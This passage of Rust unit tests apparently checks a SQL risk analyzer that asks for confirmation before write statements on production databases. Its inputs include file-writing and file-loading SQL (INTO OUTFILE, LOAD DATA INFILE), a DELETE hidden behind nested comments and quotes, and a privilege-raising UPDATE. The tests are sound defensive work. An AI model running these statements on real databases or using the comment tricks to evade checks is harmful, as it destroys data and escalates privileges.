            ("SELECT * FROM t INTO OUTFILE '/tmp/x'", "SELECT"),
            ("GRANT ALL ON t TO bob", "GRANT"),
            ("CREATE TABLE t (id int)", "CREATE"),
            ("VACUUM", "VACUUM"),
            ("SET search_path = evil", "SET"),
            ("PRAGMA journal_mode = DELETE", "PRAGMA"),
            ("LOAD DATA INFILE '/tmp/x' INTO TABLE t", "LOAD"),
            ("UPSERT INTO t VALUES (1)", "UPSERT"),
        ] {
            let f = analyze_sql_strict(sql);
            assert_eq!(f.len(), 1, "{sql}: {f:?}");
            assert_eq!(f[0].sql, sql);
            assert!(f[0].kind.contains(kind), "{sql}: {}", f[0].kind);
            // MySQL 连接走同一套判断
            assert_eq!(analyze_sql_mysql(sql, true).len(), 1, "{sql}");
        }
        // 非 prod 仍只拦黑名单
        assert!(analyze_sql("MERGE INTO t USING s ON t.id = s.id WHEN MATCHED THEN DELETE").is_empty());
        assert!(analyze_sql("INSERT INTO t VALUES (1)").is_empty());
        // 只读语句(含带引号标识符的单条 SELECT)免确认
        for sql in [
            "SELECT * FROM t WHERE id = 1",
            "SELECT * FROM \"Orders\"",
            "SELECT 1; SELECT count(*) FROM t",
            "SHOW TABLES",
            "EXPLAIN SELECT * FROM t",
            "PRAGMA table_info(t)",
            "-- 注释\nSELECT 1",
            "/* 按月 */ SELECT date_trunc('month', created_at), count(*) FROM orders GROUP BY 1",
            "SELECT `order` FROM t; SELECT \"Orders\".id FROM \"Orders\"",
        ] {
            assert!(analyze_sql_strict(sql).is_empty(), "误报: {sql}");
            assert!(analyze_sql_mysql(sql, true).is_empty(), "误报: {sql}");
        }
        // 注释、字符串里的写关键字不算;注释后面真正的写语句照样确认
        assert!(analyze_sql_strict("SELECT 'merge into' FROM t -- insert").is_empty());
        let f = analyze_sql_strict("-- 补数据\nINSERT INTO t VALUES (1)");
        assert_eq!(f.len(), 1, "{f:?}");
        // MySQL 可执行注释里的写入:按 MySQL 词法能看出来
        assert_eq!(analyze_sql_mysql("SELECT 1 /*!50000 INTO OUTFILE '/tmp/x' */", true).len(), 1);
        // 常用只读写法不误弹:函数名、列名和写关键字同名,SHOW CREATE,不带空格的 -- 注释,括号开头
        for sql in [
            "SELECT replace(name, 'a', 'b') FROM t",
            "SELECT comment, \"set\" FROM posts",
            "SHOW CREATE TABLE users",
            "SHOW CHARACTER SET",
            "(SELECT 1) UNION (SELECT 2)",
            "SELECT curdate()",
        ] {
            assert!(analyze_sql_strict(sql).is_empty(), "误报: {sql}");
            assert!(analyze_sql_mysql(sql, true).is_empty(), "误报: {sql}");
        }
        assert!(analyze_sql_strict("--------\nSELECT 1").is_empty());
        assert!(analyze_sql_strict("--注释\nSELECT 1").is_empty());
        assert!(analyze_sql_mysql(r"SELECT * FROM t WHERE n = 'it\'s; x'", true).is_empty());
        // 一条语句只列一次,不列别的词法切出的残片
        let f = analyze_sql_mysql(r"INSERT INTO t VALUES ('it\'s; ok')", true);
        assert_eq!(f.len(), 1, "{f:?}");
        let f = analyze_sql_strict("CREATE FUNCTION f() RETURNS int AS $$ SELECT 1; $$ LANGUAGE sql");
        assert!(f.len() == 1 && f[0].sql.starts_with("CREATE FUNCTION"), "{f:?}");
        // 保存点、切库不确认;SELECT … FOR UPDATE 加锁要确认
        assert!(analyze_sql_mysql("USE shop; SAVEPOINT a; ROLLBACK TO a; RELEASE SAVEPOINT a", true).is_empty());
        assert_eq!(analyze_sql_strict("SELECT * FROM t WHERE id = 1 FOR UPDATE").len(), 1);
        assert_eq!(analyze_sql_strict("SELECT * FROM t WHERE id = 1 FOR SHARE").len(), 1);
        // EXPLAIN / DESC ANALYZE 会执行里面的语句
        for sql in [
            "EXPLAIN ANALYZE CREATE TABLE t2 AS SELECT * FROM t",
            "EXPLAIN (ANALYZE) CREATE MATERIALIZED VIEW m AS SELECT 1",
            "EXPLAIN ANALYZE EXECUTE stmt",
            "EXPLAIN\nANALYZE CREATE TABLE t2 AS SELECT 1",
            "EXPLAIN -- x\n ANALYZE CREATE TABLE t2 AS SELECT 1",
        ] {
            assert_eq!(analyze_sql_strict(sql).len(), 1, "{sql}");
        }
        assert_eq!(analyze_sql_mysql("DESC ANALYZE DELETE t1 FROM t1 JOIN t2 USING (id)", true).len(), 1);
        assert!(analyze_sql_strict("EXPLAIN ANALYZE SELECT count(*) FROM t").is_empty());
        assert!(analyze_sql_mysql("DESC users", true).is_empty());
        // 夹带写入的会话语句要确认
        assert_eq!(analyze_sql_strict("COMMIT PREPARED 'x'").len(), 1);
        assert_eq!(analyze_sql_mysql("BEGIN NOT ATOMIC INSERT INTO t VALUES (1)", true).len(), 1);
        // 事务控制本身不确认,里面的写语句确认
        let f = analyze_sql_strict("BEGIN; INSERT INTO t VALUES (1); COMMIT");
        assert_eq!(f.len(), 1, "{f:?}");
        assert!(f[0].sql.starts_with("INSERT"));
        // 只读语句和写语句混在一起:只列写的那条
        let f = analyze_sql_strict("SELECT 1; MERGE INTO t USING s ON true WHEN MATCHED THEN DELETE");
        assert_eq!(f.len(), 1, "{f:?}");
        assert!(f[0].sql.starts_with("MERGE"));
        // 黑名单已命中的不再重复列
        assert_eq!(analyze_sql_strict("DROP TABLE t").len(), 1);
    }

    #[test]
    fn nested_block_comment_cannot_hide_a_write() {
        let f = analyze_sql_strict("SELECT 1 /* /* */ ' */; DELETE FROM t; --'");
        assert!(f.iter().any(|x| x.sql.contains("DELETE FROM t")), "{f:?}");
    }

    #[test]
    fn where_in_subquery_is_not_a_guard() {
        let f = analyze_sql("UPDATE users SET role = (SELECT 'admin' WHERE true)");
        assert_eq!(f.len(), 1, "{f:?}");
        assert_eq!(f[0].level, RiskLevel::Danger);
        let f = analyze_sql("DELETE FROM t USING (SELECT id FROM u WHERE x = 1) s");
        assert_eq!(f.len(), 1, "{f:?}");
        assert!(analyze_sql("UPDATE t SET a = (SELECT 1 WHERE true) WHERE id = 1").is_empty());
        assert!(analyze_sql("DELETE FROM t WHERE id IN (SELECT id FROM u)").is_empty());
    }
}
